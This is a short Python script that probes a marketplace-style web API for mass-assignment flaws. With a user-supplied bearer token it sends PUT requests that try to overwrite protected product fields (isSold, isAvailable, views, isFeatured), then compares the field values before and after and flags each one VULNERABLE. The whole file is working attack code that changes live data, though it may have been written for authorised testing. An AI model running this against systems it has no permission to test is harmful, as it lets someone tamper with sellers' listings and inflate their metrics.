

import requests

base = input("enter a url :: ")
token = input("enter a token :: ")
pid = input("enter a product id :: ")

candidate_fields = [
    {"field": "isSold", "value": True},
    {"field": "isAvailable", "value": False},
    {"field": "views", "value": 99999},
    {"field": "isFeatured", "value": True},
]


def get_product(base, pid, token):
    header = {"Authorization": f"Bearer {token}"}
    res = requests.get(f"{base}/api/physical_product/public/information/{pid}", headers=header)
    return res.json()
result = get_product(base,pid,token)

print(result)


def try_field(base, pid, token, field_name, field_value):
   
    header = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    payload = {field_name: field_value}
    res = requests.put(
        f"{base}/api/physical_product/update",
        params={"id": pid},
        json=payload,
        headers=header
    )
    return res.status_code, res.json()

res = try_field(base, pid, token, candidate_fields[0]["field"], candidate_fields[0]["value"])
print(res)


results = []

for c in candidate_fields:
    before = get_product(base, pid, token)["product"].get(c["field"])
    status, resp = try_field(base, pid, token, c["field"], c["value"])
    after = get_product(base, pid, token)["product"].get(c["field"])

    vulnerable = (after == c["value"]) and (before != c["value"])
    results.append({
        "field": c["field"],
        "before": before,
        "sent": c["value"],
        "after": after,
        "vulnerable": vulnerable
    })

for r in results:
    status = "VULNERABLE" if r["vulnerable"] else "safe/no-effect"
    print(f"[{status}] {r['field']}: before={r['before']} -> sent={r['sent']} -> after={r['after']}")

